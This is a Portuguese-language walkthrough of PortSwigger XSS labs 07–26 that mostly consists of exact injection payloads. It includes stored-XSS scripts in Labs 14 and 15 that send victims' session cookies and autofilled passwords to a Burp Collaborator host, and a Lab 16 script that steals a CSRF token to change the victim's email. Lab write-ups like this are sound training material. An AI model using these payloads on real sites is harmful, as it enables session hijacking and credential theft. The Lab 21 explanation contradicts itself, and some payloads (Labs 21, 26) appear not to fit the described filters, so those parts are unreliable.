**Por que versões antigas do jQuery são vulneráveis:**
Quando `$(location.hash)` recebe uma string que começa com `<`, jQuery trata como HTML e cria elementos DOM em vez de fazer seleção.

**Complicação:** Não é possível causar o evento `hashchange` diretamente via URL sem interação do usuário (para uma nova visita). É preciso um iframe.

**Passos de resolução:**
1. Acesse o servidor de exploit (link na interface do lab)
2. No campo "Body" do exploit server, insira o payload do iframe:

```html
<iframe src="https://[LAB-ID].web-security-academy.net/#" onload="this.src+='<img src=1 onerror=print()>'">
```

3. Clique em "Store" e depois em "Deliver exploit to victim"

**Como o payload funciona:**
- O `iframe` carrega a página com hash vazio (`#`)
- Quando o iframe termina de carregar (`onload`), appenda `<img src=1 onerror=print()>` ao hash
- Isso muda o `location.hash`, disparando o evento `hashchange`
- O jQuery processa `$('<img src=1 onerror=print()>')`, criando o elemento e inserindo no DOM
- A imagem falha, disparando `onerror=print()`

**Contexto do XSS:** DOM-based, sink `$()` (jQuery seletor), source `location.hash`, entregue via iframe

---

### Lab 07 — Reflected XSS into attribute with angle brackets HTML-encoded

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded

**Objetivo:** Executar `alert()` injetando dentro de um atributo HTML onde `<` e `>` são codificados.

**Contexto:** O input é refletido dentro do valor de um atributo `value` de um input HTML. Os colchetes angulares são codificados como `&lt;` e `&gt;`, mas as aspas não são.

**Código vulnerável (aproximado):**
```html
<input type="text" value="[INPUT DO USUÁRIO]" name="search">
```

Com `<` e `>` codificados, não é possível inserir novas tags. Porém, as aspas permitem fechar o atributo atual e adicionar novos atributos ao elemento.

**Passos de resolução:**
1. Acesse o blog e use a busca
2. Observe que `<` e `>` são codificados na resposta
3. Injete um payload que feche o atributo e adicione um event handler:

**Payload exato:**
```
" onfocus=alert(1) autofocus x="
```

**O que é refletido:**
```html
<input type="text" value="" onfocus=alert(1) autofocus x="" name="search">
```

**Como funciona:**
- A primeira `"` fecha o atributo `value`
- `onfocus=alert(1)` é adicionado como novo atributo
- `autofocus` faz o elemento receber foco automaticamente ao carregar a página
- `x="` e a `"` original fecham a sintaxe corretamente

**Contexto do XSS:** Atributo HTML (value de input), escape via fechamento de aspas

---

### Lab 08 — Stored XSS into anchor href attribute with double quotes HTML-encoded

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/stored/lab-href-attribute-double-quotes-html-encoded

**Objetivo:** Submeter um comentário que execute `alert()` quando o nome do autor é clicado.

**Contexto:** O campo "Website" do formulário de comentários é inserido no atributo `href` de um link que exibe o nome do autor. As aspas duplas são codificadas, mas o protocolo `javascript:` não é filtrado.

**HTML gerado:**
```html
<a href="[CAMPO WEBSITE]">Nome do Autor</a>
```

**Passos de resolução:**
1. Acesse qualquer post do blog
2. Vá à seção de comentários
3. Preencha os campos:
   - **Name:** qualquer nome
   - **Email:** email válido
   - **Website:** o payload (campo que vai para o `href`)
   - **Comment:** qualquer texto
4. Submeta o comentário
5. Visualize o post — clique no nome do autor para disparar o alert

**Payload exato (campo Website):**
```
javascript:alert(1)
```

**HTML resultante:**
```html
<a href="javascript:alert(1)">Nome do Autor</a>
```

**Contexto do XSS:** Atributo `href`, stored XSS, protocolo `javascript:`

---

### Lab 09 — Reflected XSS into a JavaScript string with angle brackets HTML encoded

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded

**Objetivo:** Executar `alert()` saindo de uma string JavaScript onde `<` e `>` são codificados.

**Contexto:** O input é inserido dentro de uma string JavaScript. Colchetes angulares são codificados, mas aspas simples não.

**Código JavaScript vulnerável:**
```javascript
var searchTerms = '[INPUT DO USUÁRIO]';
document.write('<img src="/resources/images/tracker.gif?searchTerms=' + encodeURIComponent(searchTerms) + '">');
```

**Passos de resolução:**
1. Acesse a busca e pesquise qualquer coisa
2. Veja o código-fonte — o input está dentro de `var searchTerms = '...'`
3. `<script>` não funciona porque `<` e `>` são codificados
4. Injete um payload que feche a string e termine o statement JavaScript

**Payload exato:**
```
'-alert(1)-'
```

**O que é gerado:**
```javascript
var searchTerms = ''-alert(1)-'';
```

**Alternativa mais limpa:**
```
';alert(1)//
```

**O que é gerado:**
```javascript
var searchTerms = '';alert(1)//';
```
O `//` comenta o restante da linha, evitando erros de sintaxe.

**Contexto do XSS:** Contexto JavaScript (string com aspas simples), source `location.search`

---

### Lab 10 — DOM XSS in document.write sink using source location.search inside a select element

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element

**Objetivo:** Executar `alert()` via DOM XSS em um elemento `<select>` gerado por `document.write`.

**Contexto:** A página de produto usa `document.write` para gerar um elemento `<select>` de lojas. O parâmetro `storeId` da URL é inserido diretamente no `document.write` dentro do `<select>`.

**Código JavaScript vulnerável:**
```javascript
var stores = ["London","Paris","Milan"];
var store = (new URLSearchParams(window.location.search)).get('storeId');
document.write('<select name="storeId">');
if (store) {
  document.write('<option selected>' + store + '</option>');
}
for (var i = 0; i < stores.length; i++) {
  if (stores[i] === store) {
    document.write('<option selected>' + stores[i] + '</option>');
  } else {
    document.write('<option>' + stores[i] + '</option>');
  }
}
document.write('</select>');
```

**Passos de resolução:**
1. Acesse uma página de produto: `/product?productId=1`
2. Adicione o parâmetro `storeId` com o payload
3. O payload precisa fechar o `<option>` e o `<select>`, depois inserir código malicioso

**Payload exato:**
```
"></select><img src=1 onerror=alert(1)>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/product?productId=1&storeId="></select><img src=1 onerror=alert(1)>
```

**O que é gerado:**
```html
<select name="storeId">
<option selected>"></select><img src=1 onerror=alert(1)></option>
...
```

Que resulta em:
```html
<select name="storeId">
<option selected>"></option></select><img src=1 onerror=alert(1)>
```

**Contexto do XSS:** DOM-based, sink `document.write()`, source `location.search`, dentro de elemento `<select>`

---

### Lab 11 — DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression

**Objetivo:** Executar `alert()` usando uma expressão AngularJS quando `<`, `>` e `"` são codificados.

**Contexto:** A página usa AngularJS (identificado pelo atributo `ng-app` no HTML). O input é refletido dentro de um elemento AngularJS, e as expressões `{{}}` são executadas pelo framework.

**Como identificar:**
```html
<body ng-app>
  ...
  <p>Você pesquisou por: {{termo_de_busca}}</p>
```

Ou o input é inserido em um contexto onde AngularJS está ativo.

**Passos de resolução:**
1. Acesse o blog e use a busca
2. Observe que `<` e `>` são codificados — não é possível inserir tags HTML
3. Mas o AngularJS processa expressões `{{}}` no conteúdo de texto
4. Injete uma expressão AngularJS que execute código JavaScript

**Payload exato:**
```
{{$on.constructor('alert(1)')()}}
```

**Como funciona:**
- `{{...}}` é a sintaxe de template do AngularJS para avaliar expressões
- `$on` é um objeto disponível no escopo AngularJS
- `.constructor` acessa o construtor (a função `Function`)
- `('alert(1)')` passa a string como corpo da função
- `()` no final invoca a função criada

**Payload alternativo:**
```
{{constructor.constructor('alert(1)')()}}
```

**Contexto do XSS:** DOM-based, Client-Side Template Injection (CSTI) via AngularJS

---

### Lab 12 — Reflected DOM XSS

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-reflected

**Objetivo:** Executar `alert()` via XSS refletido baseado em DOM.

**Contexto:** O servidor processa dados da requisição e os ecoa na resposta. Um script da página lê esses dados da resposta e os processa de forma insegura no DOM. Diferente do DOM XSS simples — o dado passa pelo servidor antes de chegar ao JavaScript cliente.

**Fluxo:**
```
Requisição → Servidor processa e ecoa dado na resposta → JavaScript cliente lê o dado da resposta e processa inseguamente
```

**Código vulnerável (aproximado):**
```javascript
// O servidor retorna algo como:
// {"searchTerm":"PAYLOAD","results":[...]}

// O JavaScript da página:
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
  if (this.readyState == 4 && this.status == 200) {
    eval('var searchResultsObj = ' + this.responseText);
  }
};
xhr.open('GET', '/search-results?search=' + encodeURIComponent(location.search.slice(7)), true);
xhr.send();
```

**Passos de resolução:**
1. Acesse o blog, abra o Burp Proxy
2. Faça uma busca normal e observe a requisição para `/search-results`
3. Veja a resposta JSON do servidor — o termo de busca aparece no JSON sem codificação adequada
4. O JS usa `eval()` na resposta, então o payload precisa sair da string JSON e executar código

**Payload exato:**
```
\"-alert(1)}//
```

**Como funciona:**
- `\"` fecha a string JSON do `searchTerm`
- `-alert(1)` é avaliado como operação aritmética (mas `alert(1)` é chamado antes)
- `}` fecha o objeto JSON
- `//` comenta o restante, evitando erro de sintaxe

**URL:**
```
https://[LAB-ID].web-security-academy.net/?search=\"-alert(1)}//
```

**Contexto do XSS:** DOM XSS refletido, sink `eval()`, dado processado pelo servidor antes de chegar ao JavaScript

---

### Lab 13 — Stored DOM XSS

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored

**Objetivo:** Submeter um comentário que execute `alert()` quando o post for visualizado.

**Contexto:** O blog carrega comentários via uma requisição fetch/XHR que retorna JSON. O JavaScript cliente processa esse JSON e insere no DOM de forma insegura.

**Código JavaScript vulnerável (aproximado):**
```javascript
// Carrega comentários via API
fetch('/post/comment?postId=' + postId)
  .then(r => r.json())
  .then(data => {
    data.comments.forEach(comment => {
      // Insere o corpo do comentário via innerHTML
      commentDiv.innerHTML = comment.body;
    });
  });
```

**Passos de resolução:**
1. Acesse um post do blog
2. Submeta um comentário com o payload XSS
3. A proteção no servidor codifica `<` e `>` para HTML entities, mas `<>` no início pode escapar
4. Use `<>` para fazer o servidor não reconhecer como tag, mas o innerHTML renderizar corretamente

**Payload exato:**
```
<><img src=1 onerror=alert(1)>
```

**Por que funciona:**
O servidor pode usar uma função de sanitização que trata `<>` vazio como inofensivo e deixa passar. O `innerHTML` então interpreta a sequência completa e cria o elemento `<img>` com o handler.

**Alternativa:**
```
<><svg onload=alert(1)>
```

**Contexto do XSS:** DOM XSS stored, sink `innerHTML`, dado armazenado e servido via JSON

---

### Lab 14 — Exploiting cross-site scripting to steal cookies

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies

**Objetivo:** Roubar o cookie de sessão de um usuário vítima que visualiza comentários do blog, e usar o cookie para acessar a conta dele.

**Contexto:** Existe uma vulnerabilidade de Stored XSS na seção de comentários. Um bot (simulando um usuário vítima) visualiza os comentários periodicamente. O objetivo é capturar o cookie de sessão do bot.

**Infraestrutura necessária:**
- Burp Collaborator (ou servidor alternativo para receber a requisição)

**Passos de resolução:**
1. Abra o Burp Suite e vá para a aba "Collaborator"
2. Clique em "Copy to clipboard" para copiar seu subdomínio Collaborator
3. Acesse um post do blog
4. Submeta um comentário com o payload abaixo (substitua `SEU-COLLABORATOR` pelo seu subdomínio):

**Payload exato (campo Comment):**
```javascript
<script>
fetch('https://SEU-COLLABORATOR.burpcollaborator.net', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
</script>
```

**Payload alternativo com imagem:**
```javascript
<script>
document.location = 'https://SEU-COLLABORATOR.burpcollaborator.net/steal?c=' + document.cookie;
</script>
```

5. Aguarde o bot visualizar o comentário
6. No Burp Collaborator, clique em "Poll now" para verificar requisições recebidas
7. Encontre o cookie de sessão (`session=...`) no corpo da requisição recebida
8. No Burp, intercepte uma requisição para o lab e substitua seu cookie pelo cookie roubado
9. Acesse `/my-account` com o cookie da vítima

**Contexto do XSS:** Stored XSS, exploração para roubo de cookie de sessão

---

### Lab 15 — Exploiting cross-site scripting to capture passwords

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords

**Objetivo:** Capturar usuário e senha da vítima (auto-preenchidos pelo gerenciador de senhas) e usá-los para logar.

**Contexto:** Stored XSS nos comentários. A vítima usa um gerenciador de senhas que preenche automaticamente suas credenciais em campos de login. O atacante cria campos de login falsos para capturar esse preenchimento automático.

**Passos de resolução:**
1. Obtenha seu subdomínio Burp Collaborator
2. Submeta um comentário com o payload abaixo:

**Payload exato (campo Comment):**
```html
<input name=username id=username>
<input type=password name=password onchange="
  if(this.value.length>1)
    fetch('https://SEU-COLLABORATOR.burpcollaborator.net', {
      method:'POST',
      mode:'no-cors',
      body: username.value+':'+this.value
    })
">
```

**Payload compacto (sem quebras de linha):**
```html
<input name=username id=username><input type=password name=password onchange="fetch('https://SEU-COLLABORATOR.burpcollaborator.net',{method:'POST',mode:'no-cors',body:username.value+':'+this.value})">
```

3. Aguarde o bot visualizar a página — o gerenciador de senhas do bot preenche os campos falsos
4. Quando a senha é preenchida, o evento `onchange` dispara e envia as credenciais
5. Verifique no Collaborator as credenciais capturadas (formato: `admin:senha123`)
6. Use as credenciais para logar na aplicação

**Por que funciona:**
Gerenciadores de senhas procuram campos com `name="username"` (ou similar) e `type="password"` na página. Quando encontram, preenchem automaticamente, sem saber que são campos falsos inseridos por XSS.

**Contexto do XSS:** Stored XSS, exploração para captura de credenciais via auto-preenchimento

---

### Lab 16 — Exploiting XSS to perform CSRF

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-csrf

**Objetivo:** Usar XSS para realizar CSRF e alterar o endereço de email da vítima.

**Contexto:** Stored XSS nos comentários. Existe proteção CSRF no formulário de alteração de email, mas como o XSS permite ler qualquer conteúdo da página, o token CSRF pode ser extraído e usado.

**Passos de resolução:**
1. Submeta um comentário com o payload abaixo:

**Payload exato (usando fetch API):**
```javascript
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get', '/my-account', true);
req.send();

function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post', '/my-account/change-email', true);
  changeReq.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
  changeReq.send('csrf=' + token + '&email=atacante@evil.com');
}
</script>
```

**Payload alternativo usando fetch:**
```javascript
<script>
fetch('/my-account')
  .then(r => r.text())
  .then(html => {
    const token = html.match(/csrf" value="(\w+)"/)[1];
    const body = 'csrf=' + token + '&email=hacker@evil.net';
    fetch('/my-account/change-email', {
      method: 'POST',
      mode: 'no-cors',
      headers: {'Content-Type': 'application/x-www-form-urlencoded'},
      body: body
    });
  });
</script>
```

2. Aguarde o bot visualizar o comentário
3. O script é executado no contexto da sessão da vítima
4. Lê a página `/my-account` da vítima
5. Extrai o token CSRF com regex
6. Usa o token para alterar o email da vítima

**Por que o CSRF token não protege aqui:**
O XSS permite que o JavaScript execute no contexto da vítima. Isso significa que ele pode fazer requisições autenticadas, ler as respostas e usar tokens CSRF — exatamente como o próprio usuário faria.

**Contexto do XSS:** Stored XSS, exploração para bypass de CSRF e alteração de dados da vítima

---

### Lab 17 — Reflected XSS into HTML context with most tags and attributes blocked

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked

**Objetivo:** Executar `print()` via XSS contornando um WAF que bloqueia a maioria das tags e atributos HTML.

**Contexto:** Existe XSS refletido mas um WAF (Web Application Firewall) bloqueia tags e atributos comuns. É preciso enumerar o que está permitido.

**Passos de resolução:**

**Passo 1: Enumerar tags permitidas com Burp Intruder**
1. Intercepte a requisição de busca no Burp
2. Envie para o Intruder
3. Defina o payload position em torno do nome da tag:
   ```
   search=<§img§>
   ```
4. Use o XSS cheat sheet da PortSwigger como lista de payloads (Export para Burp)
5. Execute o ataque — a maioria retornará 400; as permitidas retornam 200

**Resultado típico:** A tag `<body>` está permitida.

**Passo 2: Enumerar atributos/event handlers permitidos com Burp Intruder**
1. Configure o Intruder para:
   ```
   search=<body §§=1>
   ```
2. Use a lista de event handlers do cheat sheet como payloads
3. Execute — identifique qual event handler retorna 200

**Resultado típico:** `onresize` está permitido.

**Passo 3: Montar o payload**
Como o evento `onresize` é acionado quando a janela é redimensionada, o exploit precisa forçar esse redimensionamento via iframe:

**Payload para o exploit server:**
```html
<iframe src="https://[LAB-ID].web-security-academy.net/?search=<body onresize=print()>" onload=this.style.width='100px'>
```

**Payload alternativo se onbeforeinput estiver disponível:**
```html
<body onbeforeinput=print()>
```

4. Acesse o servidor de exploit, cole o payload, salve e entregue à vítima

**Contexto do XSS:** HTML context, bypass de WAF via enumeração, event handler não padrão

---

### Lab 18 — Reflected XSS into HTML context with all tags blocked except custom ones

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-all-standard-tags-blocked

**Objetivo:** Executar `alert(document.cookie)` usando uma tag HTML personalizada quando todas as tags padrão estão bloqueadas.

**Contexto:** O WAF bloqueia todas as tags HTML padrão (`<img>`, `<script>`, `<svg>`, etc.). Porém, tags customizadas (não padrão) são permitidas.

**Conceito de tags customizadas:**
Tags personalizadas em HTML são escritas em letras minúsculas com um hífen (ex: `<minha-tag>`) ou simplesmente nomes não reservados (ex: `<xss>`). Navegadores modernos as aceitam sem reclamar.

**Técnica:**
Criar uma tag customizada com:
- `id=x` para referência via fragmento de URL
- `tabindex=1` para torná-la focalizável
- `onfocus=alert(...)` para disparar ao receber foco

O fragmento `#x` na URL faz o navegador focar automaticamente no elemento com `id=x`.

**Payload exato:**
```
<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```

**Payload para o exploit server (para entregar à vítima):**
```html
<script>
location = 'https://[LAB-ID].web-security-academy.net/?search=<xss+id=x+onfocus=alert(document.cookie)+tabindex=1>#x';
</script>
```

**Contexto do XSS:** HTML context, tag customizada, event `onfocus`, fragmento de URL para auto-focus

---

### Lab 19 — Reflected XSS with some SVG markup allowed

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed

**Objetivo:** Executar `alert()` usando markup SVG quando a maioria das tags e event handlers estão bloqueados.

**Contexto:** O WAF bloqueia a maioria das tags mas permite algumas relacionadas a SVG. Event handlers padrão (`onclick`, `onerror`, `onload`) podem estar bloqueados, mas eventos SVG específicos não.

**Passos de resolução:**

**Passo 1: Enumerar tags SVG permitidas**
Use Burp Intruder para testar tags como:
```
<svg>, <animatetransform>, <animate>, <set>, <use>, <image>
```

**Resultado típico:** `<svg>` e `<animatetransform>` são permitidos.

**Passo 2: Enumerar eventos SVG permitidos**
Eventos específicos de SVG incluem:
```
onbegin, onend, onrepeat, onload, onabort, onerror
```

**Resultado típico:** `onbegin` está disponível em `<animatetransform>`.

**Payload exato:**
```html
<svg><animatetransform onbegin=alert(1) attributeName=transform>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<svg><animatetransform onbegin=alert(1) attributeName=transform>
```

**Como funciona:**
- `<svg>` cria o container SVG
- `<animatetransform>` é um elemento de animação SVG
- O atributo `onbegin` dispara quando a animação começa (imediatamente)
- `attributeName=transform` é necessário para que o elemento seja válido

**Alternativa com evento onend:**
```html
<svg><animate onend=alert(1) dur=1s attributeName=x>
```

**Contexto do XSS:** HTML context com SVG, event handler `onbegin` em elemento `<animatetransform>`

---

### Lab 20 — Reflected XSS in canonical link tag

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag

**Objetivo:** Injetar no atributo `href` de uma tag `<link rel="canonical">` e chamar `alert()` via tecla de acesso.

**Contexto:** O input do usuário (path da URL) é refletido dentro do atributo `href` de uma tag `<link>` canônica no `<head>`. Os colchetes angulares são escapados, mas a injeção de atributos é possível.

**Tag vulnerável:**
```html
<link rel="canonical" href="https://[LAB-ID].web-security-academy.net/[INPUT DO USUÁRIO]"/>
```

**Técnica — Atributo accesskey:**
O atributo `accesskey` define uma tecla de atalho para um elemento. Ao combinar com `onclick`, quando o usuário pressiona a combinação de teclas, o handler é disparado.

**Combinações de teclas por sistema:**
- Windows/Linux Chrome: `Alt+Shift+[tecla]`
- Mac Safari: `Ctrl+Alt+[tecla]`
- Mac Chrome: `Ctrl+Option+[tecla]`

**Payload exato:**
```
'accesskey='x'onclick='alert(1)
```

**URL completa (injetada no path):**
```
https://[LAB-ID].web-security-academy.net/'accesskey='x'onclick='alert(1)
```

**HTML resultante:**
```html
<link rel="canonical" href="https://[LAB-ID].web-security-academy.net/'accesskey='x'onclick='alert(1)'"/>
```

Efetivamente se torna:
```html
<link rel="canonical" href="..." accesskey='x' onclick='alert(1)'/>
```

**Para disparar:** Pressione `Alt+Shift+X` no Chrome (Windows/Linux)

**Nota importante:** Esta solução funciona apenas no Chrome.

**Contexto do XSS:** Atributo `href` de `<link>` canônica, injeção de atributo, `accesskey` para execução

---

### Lab 21 — Reflected XSS into a JavaScript string with single quote and backslash escaped

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-single-quote-backslash-escaped

**Objetivo:** Executar `alert()` saindo de uma string JavaScript onde aspas simples e barras invertidas são escapadas.

**Contexto:** O input é inserido em uma string JavaScript. A aplicação escapa `'` → `\'` e `\` → `\\`. À primeira vista parece seguro.

**Código vulnerável:**
```javascript
var searchTerms = 'PAYLOAD';
```

**O problema:** Embora a aplicação escape a aspa simples `'` → `\'`, se o atacante enviar `\'`, a app converte para `\\'`, onde:
- O primeiro `\\` é um backslash literal (escapa o segundo `\`)
- A aspa simples `'` fica livre para fechar a string!

**Análise:**
```
Input:     \'
App escapa: \\'
JS vê:    \\  +  '  =  backslash literal + fechamento de string
```

Mas na realidade, a app escapa aspas, não precisa escapar backslash (não foi implementado). Então o `\'` que o atacante envia faz a app adicionar `\` antes da aspa, mas o atacante pode adicionar seu próprio `\` antes para escapar o `\` da app:

```
Input:      \';alert(1)//
App processa: \';alert(1)//   (app escapa ' → \' mas o \ inicial não é afetado)
```

Espera — vamos ser mais precisos:

A app escapa `'` para `\'` e `\` para `\\`.

Então se você enviar `\` → app produz `\\` (backslash literal).
E se você enviar `'` → app produz `\'` (aspas escapada).
E se você enviar `\'` → app produz `\\'` (backslash + aspas escapada... ou `\\` + `'`?)

**Payload exato:**
```
\';alert(1)//
```

**O que a app retorna:**
```javascript
var searchTerms = '\\';alert(1)//';
```

O navegador interpreta `\\` como um único `\`, e a `'` seguinte fecha a string.

**Alternativa — fechar a tag script:**
```
</script><img src=x onerror=alert(1)>
```
Se a app não escapar `<` e `>`, o navegador parseia o HTML primeiro e fecha o bloco `<script>` prematuramente.

**Contexto do XSS:** Contexto JavaScript (string com aspas simples), backslash escaped

---

### Lab 22 — Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-encoded-single-quotes-escaped

**Objetivo:** Executar `alert()` saindo de uma string JavaScript onde `<`, `>`, `"` são codificados e `'` é escapada.

**Contexto:** Múltiplas proteções:
- `<` e `>` codificados como HTML entities (impede fechar `</script>`)
- `"` codificado (impede uso de aspas duplas)
- `'` escapada com `\` (impede fechar a string normalmente)

**O que não funciona:**
- `<script>alert(1)</script>` — colchetes codificados
- `";alert(1)//` — aspas duplas codificadas
- `';alert(1)//` — aspas simples escapadas com `\`

**Solução — usar HTML encoding dentro de event handler:**

Se o contexto for dentro de um atributo HTML que também é código JavaScript:
```html
<a href="#" onclick="var x='PAYLOAD'; doSomething(x);">
```

O navegador decodifica HTML entities antes de executar JavaScript. Logo, pode-se usar `&apos;` (entidade HTML para aspas simples) para contornar o escape:

**Payload exato:**
```
&apos;-alert(1)-&apos;
```

**Resultado:**
```html
<a onclick="var x='&apos;-alert(1)-&apos;';">
```

O navegador decodifica `&apos;` para `'` antes do JavaScript ser executado, resultando em:
```javascript
var x = ''-alert(1)-'';
```

**Contexto do XSS:** Contexto JavaScript dentro de atributo HTML, uso de HTML entities para bypass de escape

---

### Lab 23 — Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-onclick-event-angle-brackets-double-quotes-html-encoded-single-quotes-backslash-escaped

**Objetivo:** Submeter um comentário que execute `alert()` quando o nome do autor é clicado.

**Contexto:** O campo "Website" dos comentários é inserido em um atributo `onclick` de um elemento. As proteções incluem:
- `<` e `>` codificados
- `"` codificado
- `'` escapada com `\`
- `\` escapada com `\\`

**HTML gerado:**
```html
<a id="author" href="WEBSITE" onclick="var tracker={track(){}};tracker.track('WEBSITE');">Nome</a>
```

**Solução:** Usar HTML entities dentro do atributo `onclick`.

O navegador decodifica HTML entities antes de executar JavaScript dentro de atributos. Portanto, `&apos;` será convertido para `'` pelo HTML parser antes de chegar ao mecanismo JavaScript.

**Payload exato (campo Website):**
```
http://foo?&apos;-alert(1)-&apos;
```

**HTML resultante:**
```html
<a onclick="var tracker={track(){}};tracker.track('http://foo?&apos;-alert(1)-&apos;');">
```

O browser decodifica `&apos;` para `'` antes de executar, resultando em:
```javascript
tracker.track('http://foo?'-alert(1)-'');
```

Que executa `alert(1)`.

**Por que o URL precisa de `http://foo?`:**
A aplicação valida que o campo website começa com `http://` ou `https://`. O payload precisa começar com um URL válido. O `?` inicia os query params, onde o resto do payload é inserido.

**Contexto do XSS:** Stored XSS, atributo `onclick`, HTML entities para bypass de escape em context JavaScript

---

### Lab 24 — Reflected XSS into a template literal com caracteres Unicode-escaped

**Nivel:** Practitioner (Intermediário)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-template-literal-angle-brackets-single-double-quotes-backslash-backticks-escaped

**Objetivo:** Executar `alert()` dentro de um template literal JavaScript onde múltiplos caracteres especiais são escapados.

**Contexto:** O input é inserido dentro de uma template literal (backtick string). As seguintes proteções estão ativas:
- `<` e `>` escapados
- `'` escapada
- `"` escapada
- `\` escapada
- `` ` `` (backtick) escapado

**Código vulnerável:**
```javascript
var message = `Você pesquisou por: PAYLOAD`;
```

**Solução:** Template literals suportam expressões embutidas via `${...}`. Mesmo com todos os outros caracteres escapados, a sintaxe `${...}` pode não estar filtrada.

**Payload exato:**
```
${alert(1)}
```

**O que é refletido:**
```javascript
var message = `Você pesquisou por: ${alert(1)}`;
```

Quando o JavaScript executa, `${alert(1)}` é avaliado como expressão, chamando `alert(1)`.

**Por que funciona:**
A proteção codificou `<`, `>`, `'`, `"`, `\` e `` ` ``, mas não codificou `$`, `{` e `}`. Como esses caracteres formam a sintaxe de interpolação do template literal, são suficientes para executar código.

**Contexto do XSS:** Contexto JavaScript (template literal), exploração via `${expression}` syntax

---

### Lab 25 — Reflected XSS with event handlers and href attributes blocked

**Nivel:** Expert (Avançado)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-event-handlers-and-href-attributes-blocked

**Objetivo:** Injetar um vetor que, quando clicado, chame `alert()` — sem usar event handlers ou atributo `href`. O vetor deve conter a palavra "Click".

**Contexto:** O WAF bloqueia:
- Todos os event handlers (`onclick`, `onmouseover`, `onfocus`, etc.)
- Atributo `href`
- Mas permite algumas tags SVG e animações

**Técnica — SVG animate com attributeName=href:**

A tag `<animate>` pode animar atributos de elementos SVG. Ao animar o atributo `href` de um elemento `<a>` (anchor dentro de SVG), é possível definir o valor `javascript:alert(1)` sem usar o atributo `href` diretamente (que está bloqueado).

**Payload exato:**
```
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>
```

**Versão URL-encoded:**
```
<svg><a><animate+attributeName=href+values=javascript:alert(1)+/><text+x=20+y=20>Click+me</text></a></svg>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>
```

**Como funciona:**
- `<svg><a>` cria um link dentro de SVG
- `<animate attributeName=href values=javascript:alert(1)>` anima o atributo `href` do elemento pai (`<a>`) para o valor `javascript:alert(1)` — sem usar `href` diretamente
- `<text>` cria o texto clicável visível ("Click me")
- Quando clicado, o href animado executa o JavaScript

**Contexto do XSS:** SVG + animate + attributeName trick, sem event handlers ou href direto

---

### Lab 26 — Reflected XSS in a JavaScript URL with some characters blocked

**Nivel:** Expert (Avançado)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-url-some-characters-blocked

**Objetivo:** Executar `alert(1337)` saindo de uma URL JavaScript onde alguns caracteres são bloqueados.

**Contexto:** O input é inserido dentro de uma URL `javascript:` em um atributo `href`. Alguns caracteres estão bloqueados (provavelmente parênteses `()`, aspas, etc.).

**Técnica — throw + onerror:**
JavaScript permite chamar funções sem parênteses usando o mecanismo de exceções:

```javascript
// Normal:
alert(1337)

// Sem parênteses, usando throw:
onerror=alert;throw 1337
```

**Problema:** Em uma URL javascript:, não é possível usar espaços sem encoding.

**Payload exato:**
```
javascript:throw/**/onerror=alert,1337
```

**Versão mais completa (se o payload precisar funcionar como link):**
```
javascript:{throw/**/onerror=alert,1337}//
```

**Payload completo para o lab (pode variar):**
A URL javascript: no lab aponta para uma página de retorno. O payload completo pode ser:
```
https://[LAB-ID].web-security-academy.net/post/comment/confirmation?postId=1&returnPath=javascript:{throw/**/onerror=alert,1337}
```

